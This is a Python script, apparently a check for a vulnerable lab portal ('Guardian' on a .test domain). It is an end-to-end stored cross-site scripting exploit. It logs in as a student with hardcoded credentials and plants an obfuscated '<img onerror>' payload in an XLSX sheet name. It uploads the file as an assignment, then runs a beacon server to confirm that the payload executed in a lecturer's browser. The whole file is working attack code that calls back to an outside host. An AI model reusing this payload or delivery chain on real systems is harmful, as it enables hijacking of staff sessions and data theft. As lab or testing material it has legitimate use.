#!/usr/bin/env python3
from __future__ import annotations

import html
import queue
import re
import tempfile
import threading
import time
import zipfile
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import requests
from openpyxl import Workbook

DOMAIN = "trytopwn.test"
PORTAL = "http://portal.guardian." + DOMAIN
CALLBACKS = queue.Queue()


def check(condition: bool, label: str) -> None:
    if not condition:
        raise SystemExit("FAIL: " + label)
    print("PASS: " + label, flush=True)


def form_token(page: str) -> str:
    match = re.search(r'name="csrf_token"\s+value="([^"]+)"', page)
    if not match:
        raise RuntimeError("upload CSRF token was not rendered")
    return match.group(1)


class BeaconHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/x":
            CALLBACKS.put(self.headers.get("Referer", ""))
            self.send_response(204)
            self.end_headers()
            return
        self.send_response(404)
        self.end_headers()

    def log_message(self, _format, *_args):
        pass


def start_beacon() -> ThreadingHTTPServer:
    server = ThreadingHTTPServer(("0.0.0.0", 80), BeaconHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server


def make_attacker_xlsx(path: Path) -> None:
    # Build a valid workbook first, then alter only the sheet-name attribute
    # in the XLSX package. This models an externally supplied XLSX document
    # rather than bypassing the reader with a hand-built Spreadsheet object.
    payload = (
        '<img src=x onerror="(new Image).src=\\'http\\'+'
        'String.fromCharCode(58,47,47,97,47,120)">'
    )
    workbook = Workbook()
    workbook.active.title = "Overview"
    workbook.create_sheet("Summary")
    original = path.with_suffix(".original.xlsx")
    workbook.save(original)

    with zipfile.ZipFile(original, "r") as source, zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as target:
        for item in source.infolist():
            data = source.read(item.filename)
            if item.filename == "xl/workbook.xml":
                xml = data.decode("utf-8")
                replacement = 'name="' + html.escape(payload, quote=True) + '"'
                xml, count = re.subn(r'name="Summary"', replacement, xml, count=1)
                if count != 1:
                    raise RuntimeError("Could not replace the XLSX worksheet name")
                data = xml.encode("utf-8")
            target.writestr(item, data)
    original.unlink()


def main() -> None:
    server = start_beacon()
    try:
        student = requests.Session()
        login = student.post(
            PORTAL + "/login.php",
            data={"username": "GU0142023", "password": "GU1234"},
            allow_redirects=True,
            timeout=20,
        )
        check(login.status_code == 200 and "My Courses" in login.text, "student can reach normal assignment workflow")

        with tempfile.TemporaryDirectory(prefix="guardian-xss-player-") as directory:
            workbook_path = Path(directory) / "guardian-xss-player.xlsx"
            make_attacker_xlsx(workbook_path)
            page = student.get(PORTAL + "/student/submission.php", params={"id": "1"}, timeout=15)
            token = form_token(page.text)
            with workbook_path.open("rb") as workbook_file:
                response = student.post(
                    PORTAL + "/student/submission.php",
                    params={"id": "1"},
                    data={"csrf_token": token},
                    files={
                        "attachment": (
                            "guardian-xss-player.xlsx",
                            workbook_file,
                            "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                        )
                    },
                    allow_redirects=True,
                    timeout=25,
                )
            check(
                response.status_code == 200 and "waiting for lecturer review" in response.text,
                "attacker-controlled XLSX is accepted through normal assignment upload",
            )

        try:
            referer = CALLBACKS.get(timeout=60)
        except queue.Empty:
            raise SystemExit("FAIL: real Chromium reviewer did not execute the stored XLSX content")

        check(
            "portal.guardian." + DOMAIN in referer,
            "stored XLSX content executes in the real lecturer review browser",
        )
        print("Guardian stored-XSS browser execution smoke passed", flush=True)
    finally:
        server.shutdown()
        server.server_close()


if __name__ == "__main__":
    main()
